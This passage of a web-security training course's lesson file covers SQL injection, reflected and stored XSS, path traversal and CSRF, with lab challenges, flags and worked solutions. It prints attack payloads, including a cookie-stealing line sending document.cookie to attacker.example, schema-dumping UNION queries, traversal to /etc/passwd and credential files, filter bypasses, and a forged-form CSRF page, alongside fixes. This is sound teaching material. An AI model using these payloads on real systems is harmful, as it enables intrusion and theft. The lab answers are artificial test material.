2. The column types must be compatible. [[sqlite|SQLite]] is relaxed about this; PostgreSQL and [[mssql|MSSQL]] are strict. \`NULL\` is compatible with everything, which is why [[payload|payloads]] are full of \`NULL\`s.

## The vulnerable code

\`\`\`python
# Flask: VULNERABLE
@app.get("/search")
def search():
    q = request.args.get("q", "")
    rows = db.execute(
        f"SELECT name, description, price FROM products "
        f"WHERE released = 1 AND name LIKE '%{q}%'"
    ).fetchall()
    return render_template("search.html", rows=rows)
\`\`\`

The input sits inside a \`LIKE '%...%'\` string. Your payload has to close the string with \`'\` and then comment out the leftover \`%'\`.

## Step 1: confirm the injection

- \`q=Trail\` gives normal results.
- \`q=Trail'\` gives an error: the quote broke the string.
- \`q=Trail'--\` gives no error, just zero results. The comment removed the leftover \`%'\`, so the query is valid again, and you're the one writing it. (It finds nothing because the pattern is now \`'%Trail'\`: names *ending* in "Trail".)
- \`q=Trail%'--\` puts the wildcard back yourself, and the normal results return. Proof that you control the query.

## Step 2: count the columns with ORDER BY

\`ORDER BY 2\` means "sort by the second column". Ask for a column that doesn't exist and the database complains:

\`\`\`
' ORDER BY 1--    ok
' ORDER BY 2--    ok
' ORDER BY 3--    ok
' ORDER BY 4--    1st ORDER BY term out of range - should be between 1 and 3
\`\`\`

So the original query selects **3 columns**. Another way to find out: keep adding to \`UNION SELECT NULL\`, \`NULL,NULL\`, ... until the column-count error goes away.

## Step 3: find out which columns are displayed

\`\`\`
' UNION SELECT 'aaa','bbb','ccc'--
\`\`\`

An extra "product" appears, with \`aaa\` as its name and \`bbb\` as its description. Those positions are your output channels.

## Step 4: read the schema

Every database describes itself in tables you can query:

| Database | Where tables are listed | Query |
|---|---|---|
| SQLite | \`sqlite_master\` (alias \`sqlite_schema\`) | \`SELECT name, sql FROM sqlite_master WHERE type='table'\` |
| MySQL / PostgreSQL / MSSQL | \`information_schema.tables\` and \`.columns\` | \`SELECT table_name, column_name FROM information_schema.columns\` |
| Oracle | \`all_tables\`, \`all_tab_columns\` | \`SELECT table_name FROM all_tables\` |

In SQLite the \`sql\` column holds the original \`CREATE TABLE\` statement, so you get every column name in one go:

\`\`\`
' UNION SELECT name, sql, NULL FROM sqlite_master--
\`\`\`

## Step 5: read the data

Once you know a table and its columns:

\`\`\`
' UNION SELECT some_column, other_column, NULL FROM some_table--
\`\`\`

If only **one** column is displayed, concatenate: \`username || ':' || password\` in SQLite and PostgreSQL, \`CONCAT(username, ':', password)\` in MySQL. If only one row is displayed, use \`LIMIT 1 OFFSET n\`, or aggregate with \`group_concat()\` / \`string_agg()\`.

## When nothing is displayed

Not every injection gives you output. The techniques get slower, but they still work:

- **[[error-based|Error-based]]**: force a conversion error whose message contains the data.
- **[[blind-injection|Boolean blind]]**: \`' AND substr((SELECT secret FROM t),1,1)='F'--\`. Does the page change?
- **[[time-based|Time-based blind]]**: make the database sleep when a condition is true (\`pg_sleep\`, \`SLEEP()\`).

Tools like **[[sqlmap|sqlmap]]** automate all of these. Learn the techniques by hand first, so you know what the tool is doing and can tell when it's wrong.

## The fix

The same as before: **[[parameterized-query|parameterize]]**. A \`LIKE\` pattern is still a value, so bind it:

\`\`\`python
# Flask: FIXED
like = "%" + q.replace("!", "!!").replace("%", "!%").replace("_", "!_") + "%"
rows = db.execute(
    "SELECT name, description, price FROM products "
    "WHERE released = 1 AND name LIKE ? ESCAPE '!'",
    (like,),
).fetchall()
\`\`\`

\`\`\`js
// Node (node-postgres): FIXED
const { rows } = await pool.query(
  'SELECT name, description, price FROM products WHERE released AND name ILIKE $1',
  ['%' + q + '%'],
)
\`\`\`

Escaping \`%\` and \`_\` in the Python version isn't the security fix: the [[placeholder|placeholder]] is. It just stops users' own wildcards from matching more than they meant to, and from triggering cheap "match everything" scans of big tables.

## Defense in depth

- **[[least-privilege|Least privilege]]**: the web app's database user shouldn't be able to read tables the web app doesn't need. If secrets must be in the database, put them in a separate schema with a separate role.
- Better, don't keep secrets like [[api-key|API keys]] in application tables at all. Use a [[secret-manager|secret manager]].
- Show generic error pages. In the lab, the \`ORDER BY\` error tells you the exact column count.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: what else is in the shop database?',
        brief: `**Ridgeline Outdoor** has a product search. The database behind it holds more than products: somewhere there's a table of secrets, and one of its rows is the flag.

Work through it step by step: confirm the injection, count the columns, list the tables, then read the one you want.`,
        flag: 'FLAG{union_select_reads_everything}',
        hints: [
          'Search for `Trail\'`, then `Trail\'--`. The first breaks the query and the second is valid again (no error), so you are writing SQL. Next, try `\' ORDER BY 1--`, `\' ORDER BY 2--`, ... until it errors.',
          'The query has 3 columns. `\' UNION SELECT name, sql, NULL FROM sqlite_master--` lists every table along with its CREATE statement.',
          'There is a table called `vault_entries` with columns `label` and `secret`: `\' UNION SELECT label, secret, NULL FROM vault_entries--`',
        ],
        solution: `
Type each payload into the search box (or put it, URL-encoded, after \`?q=\`):

\`\`\`
Trail'                                     -> error: the quote broke the query
' ORDER BY 3--                             -> works
' ORDER BY 4--                             -> "1st ORDER BY term out of range - should be between 1 and 3"
' UNION SELECT 'a','b','c'--               -> an extra "product" named a appears
' UNION SELECT name, sql, NULL FROM sqlite_master--
      -> products, customers, vault_entries (id, label, secret)
' UNION SELECT label, secret, NULL FROM vault_entries--
      -> ctf: FLAG{union_select_reads_everything}
\`\`\`

Bonus: \`' OR 1=1--\` also shows the unreleased prototype, because it cancels the \`released = 1\` filter.`,
        scenario: {
          startUrl: 'http://shop.ridgeline.lab/search',
          hosts: {
            '10.10.3.30': { names: ['shop.ridgeline.lab'], ports: { 80: { service: 'http', version: 'gunicorn 22.0', http: shopHandler } } },
          },
        },
        test: {
          http: [
            { url: `http://shop.ridgeline.lab/search?q=${enc("' ORDER BY 4--")}` },
            { url: `http://shop.ridgeline.lab/search?q=${enc("' UNION SELECT name, sql, NULL FROM sqlite_master--")}` },
            { url: `http://shop.ridgeline.lab/search?q=${enc("' UNION SELECT label, secret, NULL FROM vault_entries--")}` },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 4 */
    {
      id: 'xss-reflected',
      title: 'Reflected XSS',
      summary: 'Input echoed into HTML becomes code in the victim’s browser.',
      minutes: 25,
      body: `
## SQL injection's sibling, in the browser

[[xss|Cross-site scripting]] (XSS) is injection where the interpreter is the **victim's browser**. The server takes input and puts it into an HTML page without encoding it, and the browser can't tell the site's markup from the attacker's.

\`\`\`js
// Express: VULNERABLE
app.get('/search', (req, res) => {
  res.send(\`<h2>Results for: \${req.query.q}</h2>\` + renderResults(req.query.q))
})
\`\`\`

Visit \`/search?q=<script>alert(1)</script>\` and the page contains a real \`<script>\` element. It runs **in the site's [[origin|origin]]**: the [[sop|same-origin policy]] now protects the attacker's code, not you.

**[[reflected-xss|Reflected]]** XSS means the [[payload|payload]] travels in the request (usually the URL) and is echoed straight back. To hit someone, the attacker gets them to open a crafted link: in a [[phishing|phishing]] email, a chat message, or a redirect from another site.

## What an attacker does with it

\`alert(1)\` is only the proof. A real payload, running as the victim on the victim's [[session|session]], can:

- read anything the page can see: account details, [[csrf-token|CSRF tokens]], API responses;
- make **authenticated requests** with \`fetch()\`: change the email, add an [[ssh-key|SSH key]], transfer money;
- read \`document.cookie\` and send any [[cookie|cookie]] **without [[httponly|\`HttpOnly\`]]** to the attacker;
- rewrite the page into a convincing fake login form.

## Contexts: where the input lands decides the payload

Encoding must match the **context** the data lands in. The same input needs different handling in each:

| Context | Vulnerable template | Breakout payload |
|---|---|---|
| HTML body | \`<p>Hi \${name}</p>\` | \`<img src=x onerror=alert(1)>\` |
| Quoted attribute | \`<input value="\${q}">\` | \`"><svg onload=alert(1)>\` or \`" autofocus onfocus="alert(1)\` |
| Unquoted attribute | \`<input value=\${q}>\` | \`x onmouseover=alert(1)\` (a space is enough) |
| URL attribute | \`<a href="\${url}">\` | \`javascript:alert(1)\`, even with quotes encoded |
| Inside a JS string | \`<script>var q = '\${q}'</script>\` | \`';alert(1)//\` or \`</script><script>alert(1)</script>\` |

Notes on that table:

- Inside a \`<script>\` block, the HTML parser looks for \`</script>\` **before** the JavaScript parser runs. Escaping quotes for JavaScript isn't enough: \`<\` must be encoded too. Safer still, put data in a \`data-\` attribute or a JSON block and read it from there.
- \`href\` and \`src\` need a **scheme check** (allow \`https:\` and \`mailto:\`) as well as encoding.
- Inserting HTML with \`innerHTML\` from data in \`location\`, \`postMessage\` or \`fetch\` results is **[[dom-xss|DOM XSS]]**. It's the same bug in your frontend code, and the server may never see the payload.

## The fix: encode on output, for the context

At the moment the data goes into the page, convert the characters that mean something in HTML into [[html-entity|entities]]:

| Character | Entity |
|---|---|
| \`<\` | \`&lt;\` |
| \`>\` | \`&gt;\` |
| \`&\` | \`&amp;\` |
| \`"\` | \`&quot;\` |
| \`'\` | \`&#39;\` |

In practice you don't call an escape function by hand. **Use a [[template-engine|template engine]] that [[auto-escaping|auto-escapes]]**, and don't bypass it:

\`\`\`js
// Express + an auto-escaping template engine: FIXED
res.render('search', { q: req.query.q })   // template: <h2>Results for: {{ q }}</h2>
\`\`\`

\`\`\`python
# Flask/Jinja2: FIXED (autoescape is on by default for .html templates)
return render_template("search.html", q=request.args.get("q", ""))
# The bug comes back if you write {{ q | safe }} or Markup(q)
\`\`\`

React and Vue escape everything you interpolate. Their holes are \`dangerouslySetInnerHTML\`, \`v-html\`, \`href={userUrl}\` (\`javascript:\` URLs) and direct DOM manipulation. If you really need to render user-supplied HTML, run it through **[[dompurify|DOMPurify]]** (client) or an equivalent [[sanitizer|allowlist sanitizer]] on the server (next lesson).

Why **on output** and not when the input arrives? Because only at output time do you know the context. The same string may go into HTML, a JSON API, a CSV export and an email subject, and each needs different encoding. Validating input ("a username matches \`[a-z0-9_]{3,20}\`") is good hygiene, but it doesn't replace encoding.

## Defense in depth: Content Security Policy

A **[[csp|CSP]]** header tells the browser which scripts it may run:

\`\`\`http
Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
\`\`\`

With a [[nonce|nonce]]-based policy, an injected \`<script>\` or \`onerror=\` handler doesn't run, because it doesn't carry this response's nonce. CSP doesn't remove the HTML injection itself (attackers can still inject forms and links), and \`'unsafe-inline'\` switches off most of its protection. Treat it as a seatbelt, not a fix.

Also set \`HttpOnly\` on session cookies, so a single XSS bug doesn't also hand over the session token.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: search the docs, run a script',
        brief: `**Skyport Docs** has a search page that repeats your search term back to you. Make the page run JavaScript by calling \`alert()\` from a script you inject. When it fires, the lab shows you the flag.

Use **View source** to see where your input ends up and whether it was encoded.`,
        flag: 'FLAG{reflected_input_became_code}',
        hints: [
          'Search for `<b>hello</b>`. Is "hello" bold in the heading? Check View source: in the search box’s `value` the input is encoded, in the heading it isn’t.',
          'Anything you can put in HTML, you can put in that heading, including a `<script>` element.',
          'Search for `<script>alert(1)</script>`, or `<img src=x onerror=alert(1)>`.',
        ],
        solution: `
Search for:

\`\`\`html
<script>alert(1)</script>
\`\`\`

The URL becomes \`/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E\` and the response contains \`<h2>Results for: <script>alert(1)</script></h2>\`. The script runs and the flag appears under the lab. That URL is exactly what an attacker would send to a victim.

View source also shows that the copy in \`<input value="...">\` *is* encoded (\`&lt;script&gt;\`). The developer encoded one context and forgot the other. **Fix:** render through an auto-escaping template, so every interpolation is encoded.`,
        scenario: {
          startUrl: 'http://docs.skyport.lab/',
          alertFlag: 'FLAG{reflected_input_became_code}',
          hosts: {
            '10.10.3.40': { names: ['docs.skyport.lab'], ports: { 80: { service: 'http', version: 'nginx 1.24', http: docsHandler } } },
          },
        },
        test: {
          http: [{ url: `http://docs.skyport.lab/search?q=${enc('<script>alert(1)</script>')}` }],
          expect: 'Results for: <script>alert\\(1\\)</script>',
        },
      },
    },

    /* ------------------------------------------------------------------ 5 */
    {
      id: 'xss-stored',
      title: 'Stored XSS and why blacklists fail',
      summary: 'A payload saved once runs for every visitor, and filtering out "bad" tags doesn’t stop it.',
      minutes: 25,
      body: `
## Like reflected XSS, but it runs for everyone

In **[[stored-xss|stored]]** (persistent) [[xss|XSS]], the [[payload|payload]] is saved (in a comment, a profile name, a support ticket) and served to **every** user who views that content. Nobody has to click a crafted link. Often the most valuable viewer is an **administrator** reviewing user content in a back-office panel.

\`\`\`js
// Express: VULNERABLE
app.post('/post', (req, res) => {
  db.insert('posts', { name: req.body.name, msg: stripScripts(req.body.message) })
  res.redirect('/')
})
app.get('/', async (req, res) => {
  const posts = await db.all('posts')
  res.send(posts.map(p => \`<div><b>\${escape(p.name)}</b> \${p.msg}</div>\`).join(''))
})
\`\`\`

The developer wanted users to be able to use \`<b>\` and \`<i>\`, so they didn't escape the message. To be "safe", they strip \`<script>\` tags instead.

## Why blacklists lose

A [[denylist|blacklist]] tries to list everything dangerous. HTML offers far too many ways to run code:

\`\`\`html
<img src=x onerror=alert(1)>              <!-- broken image fires onerror -->
<svg onload=alert(1)>                     <!-- fires as soon as it's parsed -->
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<a href="jav&#x61;script:alert(1)">x</a>  <!-- entity inside the scheme -->
<iframe srcdoc="<script>alert(1)</script>">
\`\`\`

There are **dozens of [[event-handler|event-handler attributes]]**, and new ones arrive with new browser features. Filters also tend to fail in the same few ways:

| Filter mistake | Bypass |
|---|---|
| Case-sensitive match on \`<script>\` | \`<ScRiPt>alert(1)</ScRiPt>\`: HTML tag names are case-insensitive |
| Removes \`<script>\` only once | \`<scr<script>ipt>alert(1)</script>\`: removing the inner tag rebuilds the outer one |
| Blocks \`<script>\` only | Any event handler, as above |
| Blocks \`javascript:\` literally | [[html-entity\\|HTML entities]], or tab and newline characters inside the scheme |
| Filters the input, then the data is decoded again later | [[double-encoding\\|Double URL encoding]] (\`%253C\`) |

The filter has to predict every quirk of the HTML parser. The attacker only needs to find one it missed.

## The impact: session theft and beyond

Suppose the [[session|session]] [[cookie|cookie]] was set without [[httponly|\`HttpOnly\`]]:

\`\`\`html
<img src=x onerror="new Image().src='https://attacker.example/c?'+document.cookie">
\`\`\`

Every visitor's session token is sent to the attacker, who pastes it into their own browser and is now logged in as that user. Without access to the cookie, the payload can still act **inside** the page (\`fetch('/admin/users', {method: 'POST', ...})\`), read [[csrf-token|CSRF tokens]], or spread itself by posting copies of the payload. In 2005 the **[[samy-worm|Samy]]** worm infected over a million MySpace profiles in about a day this way.

So \`HttpOnly\` is worth setting, but it removes only one consequence of the bug.

## The fix

**1. [[output-encoding|Escape on output]] by default.** If users don't need formatting, store plain text and escape it when rendering. That's the [[auto-escaping|auto-escaping]] template from the last lesson.

**2. If you must accept rich text, use an [[sanitizer|allowlist sanitizer]].** It parses the HTML properly and keeps only elements and attributes known to be safe, instead of trying to remove the dangerous ones.

\`\`\`js
// Node: FIXED
import sanitizeHtml from 'sanitize-html'
const clean = sanitizeHtml(req.body.message, {
  allowedTags: ['b', 'i', 'em', 'strong', 'a', 'p', 'br'],
  allowedAttributes: { a: ['href'] },
  allowedSchemes: ['https', 'mailto'],
})
\`\`\`

\`\`\`python
# Python: FIXED
import nh3
clean = nh3.clean(message, tags={"b", "i", "em", "strong", "a", "p", "br"},
                  attributes={"a": {"href"}}, url_schemes={"https", "mailto"})
\`\`\`

On the client, **[[dompurify|DOMPurify]]** does the same for HTML you're about to put into the DOM. Better still, use a restricted markup language such as Markdown with raw HTML turned off, so users can't send HTML at all.

**3. Sanitize when you render, not only when you store.** Data reaches your database from many places: imports, admin tools, old rows saved before the filter existed. Sanitizing at render time covers all of them.

**4. [[defense-in-depth|Defense in depth]]**: \`HttpOnly\` session cookies, a [[nonce|nonce]]-based [[csp|CSP]], and admin panels on a separate [[origin|origin]], so an XSS in user content can't drive them.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the café guestbook',
        brief: `**Café Lumen**'s guestbook lets visitors leave messages with "basic formatting". After an incident, the developer added a filter that strips \`<script>\` tags. Every message is shown to every visitor, including the owner.

Post a message that runs \`alert()\` when the guestbook is viewed. For extra credit, make it show \`document.cookie\`: that's the session token a real attacker would steal.`,
        flag: 'FLAG{blacklists_never_list_everything}',
        hints: [
          'Post `<b>test</b>`, then `<script>alert(1)</script>`, and check with View source what was saved. Changing the case won’t help: this filter ignores case and runs repeatedly.',
          'You don’t need a `<script>` tag to run JavaScript. Which HTML elements run code when something happens to them, such as an image failing to load?',
          'Message: `<img src=x onerror=alert(document.cookie)>`',
        ],
        solution: `
1. Post \`<script>alert(1)</script>\`. View source shows it was saved as plain \`alert(1)\`: the tags were removed.
2. Post a payload with no script tag:

\`\`\`html
<img src=x onerror=alert(document.cookie)>
\`\`\`

The filter only knows about \`<script>\` and \`javascript:\`, so the tag is stored unchanged. The browser fails to load \`x\`, fires \`onerror\`, and the alert shows \`session=guest-7f3a91c2\`. That cookie has no \`HttpOnly\` flag, so a real payload could send it to the attacker. The flag appears under the lab.

**Fix:** escape messages on output, or run them through an allowlist sanitizer (sanitize-html, nh3, DOMPurify). Set \`HttpOnly\` on the session cookie.`,
        scenario: {
          startUrl: 'http://guestbook.cafelumen.lab/',
          alertFlag: 'FLAG{blacklists_never_list_everything}',
          hosts: {
            '10.10.3.50': { names: ['guestbook.cafelumen.lab'], ports: { 80: { service: 'http', version: 'Apache 2.4.62', http: guestbookHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://guestbook.cafelumen.lab/post', headers: FORM, body: `name=eve&message=${enc('<script>alert(1)</script>')}` },
            { method: 'POST', url: 'http://guestbook.cafelumen.lab/post', headers: FORM, body: `name=eve&message=${enc('<img src=x onerror=alert(document.cookie)>')}` },
            { url: 'http://guestbook.cafelumen.lab/' },
          ],
          expect: '<img src=x onerror=alert\\(document\\.cookie\\)>',
        },
      },
    },

    /* ------------------------------------------------------------------ 6 */
    {
      id: 'path-traversal',
      title: 'Path traversal and local file read',
      summary: '`../` walks out of the folder you meant to serve, and naive filters don’t stop it.',
      minutes: 20,
      body: `
## The bug

Any feature that builds a file path from user input (downloads, avatars, templates, "export as PDF", language packs) can let a user ask for a file you never meant to serve.

\`\`\`python
# Flask: VULNERABLE
BASE = "/var/www/reportly/files/"

@app.get("/download")
def download():
    name = request.args["file"]
    return send_file(BASE + name)
\`\`\`

\`?file=q1-report.pdf\` reads \`/var/www/reportly/files/q1-report.pdf\`. But \`..\` means "parent directory", so:

\`\`\`
?file=../../../../etc/passwd
  -> /var/www/reportly/files/../../../../etc/passwd
  -> /etc/passwd
\`\`\`

Extra \`../\` are harmless, because the parent of \`/\` is \`/\`. Attackers usually send more than they need.

## What's worth reading

With a file-read [[primitive|primitive]], start with files the web server's user can read:

| File | Why |
|---|---|
| [[etc-passwd\\|\`/etc/passwd\`]] | Proves the bug. Lists users and their home directories |
| The app's own source and config: \`app.py\`, [[dotenv\\|\`.env\`]], \`config/*.yml\`, \`web.config\` | Database passwords, [[api-key\\|API keys]], [[signing-secret\\|signing secrets]] |
| \`/proc/self/environ\`, \`/proc/self/cmdline\` | The process's [[environment-variable\\|environment variables]] and arguments: secrets again |
| \`~/.ssh/id_rsa\`, \`~/.aws/credentials\`, \`~/.git-credentials\` | Keys to other systems |
| Log files | Sometimes the way to turn file *inclusion* into code execution |

A stolen **signing secret** (a [[jwt|JWT]] key, Rails' \`secret_key_base\`, Django's \`SECRET_KEY\`) often leads further: forged [[session|sessions]], and sometimes [[rce|remote code execution]].

**[[lfi|LFI]] (local file inclusion)** is the more dangerous variant. There the path is passed to something that *executes* the file, such as PHP's \`include\` or a [[template-engine|template engine]] loading a template by name, not just to something that returns it.

## Why the obvious filters fail

| Filter | Bypass |
|---|---|
| \`name.replace("../", "")\` (one pass) | \`....//\`: removing the inner \`../\` leaves \`../\` |
| Blocks \`../\` but not \`..\\\` | Windows servers accept backslashes as separators |
| Checks the raw string, but the framework decodes it again later | \`%2e%2e%2f\`, or [[double-encoding\\|double encoding]]: \`%252e%252e%252f\` |
| "Must start with \`/var/www/files\`", checked on the *[[normalization\\|unnormalized]]* string | \`/var/www/files/../../../etc/passwd\` starts with it |
| "Must end with \`.pdf\`" | Old C-based runtimes cut the string at a [[null-byte\\|null byte]] (\`%00\`). Today you need a file that really ends that way, or another bug |
| Absolute paths not considered | In Python, \`os.path.join(BASE, "/etc/passwd")\` returns \`/etc/passwd\` |

The last row catches many developers: Python's \`os.path.join\` and Node's \`path.resolve\` both throw away everything before an absolute argument.

## The fix

**Best: don't use user input as a path at all.** Take an ID and map it to a file on the server:

\`\`\`python
REPORTS = {"q1": "q1-report.pdf", "q2": "q2-report.pdf"}   # or a database table
fname = REPORTS.get(request.args.get("id"))
if not fname:
    abort(404)
return send_from_directory(BASE, fname)
\`\`\`

**If you must accept a filename, resolve it first, then check that the resolved path is inside the base directory.**

\`\`\`python
# Python: FIXED
from pathlib import Path
BASE = Path("/var/www/reportly/files").resolve()

target = (BASE / request.args["file"]).resolve()     # resolves .. and symlinks
if not target.is_relative_to(BASE) or not target.is_file():
    abort(404)
return send_file(target)
# Flask's send_from_directory(BASE, name) does this check for you.
\`\`\`

\`\`\`js
// Node: FIXED
import path from 'node:path'
const BASE = path.resolve('/var/www/reportly/files')

const target = path.resolve(BASE, req.query.file)
if (!target.startsWith(BASE + path.sep)) return res.sendStatus(404)
res.sendFile(target)
\`\`\`

The order matters: **normalize first, check second.** The check then runs against the path the OS will actually open, so encoded dots, doubled slashes and \`....//\` tricks no longer matter. Note the \`BASE + path.sep\`: without the separator, \`/var/www/reportly/files-old\` would pass a \`startsWith\` check.

[[defense-in-depth|Defense in depth]]: run the app as a user that can't read anything it doesn't need, keep secrets out of files on the app's filesystem (inject them as environment variables at runtime, or use a [[secret-manager|secret manager]]), and run the app in a [[container|container]] with a minimal, read-only filesystem.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the download centre',
        brief: `**Reportly** serves investor reports through \`/download?file=...\`. After a pentest finding (ticket SEC-112), the developer "fixed" path traversal by stripping \`../\` from the filename.

The app's config file lives outside the web root, and it contains the signing key: that's your flag. The app's own source code, one directory above the reports, tells you where the config is.`,
        flag: 'FLAG{dot_dot_slash_escapes_the_web_root}',
        hints: [
          'Open a report and look at the URL. Then try `?file=../app.py`. The "File not found" message shows the name *after* filtering. What happened to your `../`?',
          'The filter removes every `../` it finds, but only in one pass. What string turns into `../` once a `../` is removed from the middle of it?',
          '`....//` becomes `../`. The reports are in `/var/www/reportly/files/`, so `....//app.py` reads the source, and `....//....//....//....//etc/reportly/reportly.conf` reads the config.',
        ],
        solution: `
\`\`\`
/download?file=../app.py
    -> "File not found: app.py"   (the ../ was stripped)
/download?file=....//app.py
    -> the Flask source. A comment points to /etc/reportly/reportly.conf
/download?file=....//....//....//....//etc/reportly/reportly.conf
    -> signing_key = FLAG{dot_dot_slash_escapes_the_web_root}
\`\`\`

\`....//\` has a \`../\` in its middle. Removing it once leaves \`../\` behind. After filtering, the path is \`/var/www/reportly/files/../../../../etc/reportly/reportly.conf\`, which normalizes to \`/etc/reportly/reportly.conf\`. (\`....//....//....//....//etc/passwd\` works too.)

**Fix:** map IDs to files, or resolve the full path and check that it's still inside the base directory. Don't try to clean the input string.`,
        scenario: {
          startUrl: 'http://reports.reportly.lab/',
          hosts: {
            '10.10.3.60': { names: ['reports.reportly.lab'], ports: { 80: { service: 'http', version: 'gunicorn 22.0', http: reportsHandler } } },
          },
        },
        test: {
          http: [
            { url: 'http://reports.reportly.lab/download?file=../app.py' },
            { url: 'http://reports.reportly.lab/download?file=....//app.py' },
            { url: 'http://reports.reportly.lab/download?file=....//....//....//....//etc/reportly/reportly.conf' },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 7 */
    {
      id: 'csrf',
      title: 'Cross-site request forgery (CSRF)',
      summary: 'The browser attaches cookies to requests the user never meant to send.',
      minutes: 25,
      body: `
## The confused browser

The **browser** attaches [[cookie|cookies]] automatically to requests going to the site that set them, no matter which page triggered the request. If your server decides "this request is from Alice" only because Alice's cookie came with it, then any page Alice visits can send requests *as Alice*.

That is **[[csrf|cross-site request forgery]]**. The attacker can't read the response ([[sop|SOP]] blocks that), but usually doesn't need to: the state change *is* the attack.

\`\`\`html
<!-- on attacker.example. Alice only has to open this page while logged in to the bank -->
<form action="https://bank.example/account/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.example">
</form>
<script>document.forms[0].submit()</script>
\`\`\`

Changing the contact email is a classic first step to **[[account-takeover|account takeover]]**: the attacker then clicks "forgot password", and the reset link goes to them.

## GET makes it trivial

If the state change is a **GET**, the attacker doesn't even need a page of their own:

\`\`\`html
<img src="https://bank.example/account/email?email=attacker@evil.example">
\`\`\`

A link in an email, an image in a forum post, a chat preview: anything that makes the victim's browser load the URL. [[http|HTTP]]'s rule that **GET must be safe** (have no side effects) isn't pedantry; the whole web assumes it. Browsers prefetch links, crawlers follow them, proxies cache them, and, as you'll see below, [[samesite|SameSite]] cookies let them through.

\`\`\`js
// Express, VULNERABLE: a state change on GET, authenticated only by the cookie
app.get('/account/email', requireSession, (req, res) => {
  db.users.update(req.user.id, { email: req.query.email })
  res.redirect('/account')
})
\`\`\`

## What SameSite changes, and what it doesn't

\`SameSite\` (lesson 1) was designed to stop CSRF:

| Cookie | Cross-site form POST | Cross-site \`<img>\` / \`fetch\` | Cross-site **link click (top-level GET)** |
|---|---|---|---|
| \`SameSite=None\` | sent | sent | sent |
| \`SameSite=Lax\` (Chrome's default) | **not sent** | **not sent** | **sent** |
| \`SameSite=Strict\` | not sent | not sent | not sent |

\`Lax\` stops the hidden-form attack and the \`<img>\` attack. It **does not** stop a victim clicking, or being redirected to, a link whose GET changes state. So a GET with side effects is exploitable even in a modern browser with good defaults. There are other gaps too:

- **[[same-site|Same-site]] isn't same-origin.** An attacker who controls \`blog.example.com\`, or finds an [[xss|XSS]] there, is *same-site* with \`bank.example.com\`, so SameSite lets their requests through.
- **Defaults differ.** Chrome's Lax-by-default only applies when the cookie doesn't set \`SameSite\` itself, and for two minutes after such a cookie is set, Chrome still sends it on cross-site top-level POSTs. Older browsers and some embedded webviews don't enforce SameSite at all.
- **[[method-override|Method override]].** Frameworks that accept \`?_method=POST\` on a GET let an attacker turn a top-level GET into a POST.

SameSite is a strong second layer, not your only one.

## The fixes

**1. Never change state on GET.** Use \`POST\`/\`PUT\`/\`PATCH\`/\`DELETE\`, and make your router reject the wrong method.

**2. Put a [[csrf-token|CSRF token]] on every state-changing request.** It's a random per-session (or per-form) value that the server puts in the form and checks on submit. SOP stops the attacker's page from reading it, so the attacker can't forge a valid request.

\`\`\`js
// Express: FIXED (synchronizer-token pattern; in practice use your framework's
// CSRF middleware or a maintained library such as csrf-csrf)
app.get('/account', requireSession, (req, res) => {
  res.render('account', { csrf: req.session.csrfToken })  // <input type=hidden name=_csrf value="{{csrf}}">
})
app.post('/account/email', requireSession, (req, res) => {
  if (!constantTimeEqual(req.body._csrf, req.session.csrfToken)) return res.sendStatus(403)
  db.users.update(req.user.id, { email: req.body.email })
  res.redirect('/account')
})
\`\`\`

Django, Rails, Laravel and Spring Security turn CSRF protection on by default. The usual bugs there are \`@csrf_exempt\` added to endpoints "to make the integration work", and APIs that accept form-encoded bodies with cookie [[authentication|authentication]].

**3. Cookie flags.** Use \`SameSite=Lax\` or \`Strict\` on [[session|session]] cookies. \`Strict\` suits high-value apps like banking or admin panels, where looking logged out after following a link is acceptable.

**4. Check where the request came from.** Modern browsers send \`Sec-Fetch-Site: cross-site\` on cross-site requests. Rejecting cross-site non-GET requests based on it, or on the \`Origin\` header, is a cheap extra layer.

**5. Re-authenticate for critical actions.** Changing the email, the password or [[mfa|2FA]] settings should require the current password or a fresh 2FA code. Then neither CSRF nor XSS can do it silently.

**APIs that use [[bearer-token|\`Authorization: Bearer\`]] headers** instead of cookies aren't vulnerable to classic CSRF, because the browser doesn't attach that header automatically. If you move the token into a cookie "for convenience", CSRF is back.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: take over the bank admin',
        brief: `**Hollow Bank** lets customers change their contact email, and password resets go to that address. Log in with the demo account (\`alice\` / \`alice123\`) and look at how the email change works.

The bank's **Support** page lets anyone report a suspicious link, and an admin who is logged in to the bank opens every reported link. Get the admin account's contact email changed to an address you control. The flag appears when that happens.`,
        flag: 'FLAG{get_requests_must_be_safe}',
        hints: [
          'Change alice’s email and watch the **Network** tab. Which method and URL does the change use? Is there anything in the request, apart from the cookie, that proves it came from the bank’s own page?',
          'The change is a plain GET: `/account/email?email=...`. Whoever opens that URL while logged in changes *their own* email.',
          'Report this link on the Support page: `http://bank.hollow.lab/account/email?email=you@attacker.lab`',
        ],
        solution: `
1. Log in as \`alice\` / \`alice123\` and change the email. The Network tab shows:

\`\`\`
GET /account/email?email=new%40example.com HTTP/1.1
cookie: sid=usr-...
\`\`\`

The method is GET, there's no CSRF token, and the only thing that identifies the user is the cookie.

2. Go to **Support** and report:

\`\`\`
http://bank.hollow.lab/account/email?email=you@attacker.lab
\`\`\`

The admin's browser opens it with the admin's session cookie attached, and the bank changes the **admin's** email. The flag appears. A real attacker would now use "forgot password".

This works even with \`SameSite=Lax\`, because a top-level GET navigation still carries Lax cookies. **Fix:** make the change a POST with a CSRF token, ask for the current password, and use \`SameSite=Strict\` for the banking session.

(You don't need to be logged in to report the link. Logging in just helps you find the vulnerable request.)`,
        scenario: {
          startUrl: 'http://bank.hollow.lab/',
          hosts: {
            [BANK_IP]: { names: ['bank.hollow.lab'], ports: { 80: { service: 'http', version: 'nginx 1.24', http: bankHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://bank.hollow.lab/login', headers: FORM, body: 'username=alice&password=alice123' },
            { url: 'http://bank.hollow.lab/account/email?email=alice2%40example.com' },
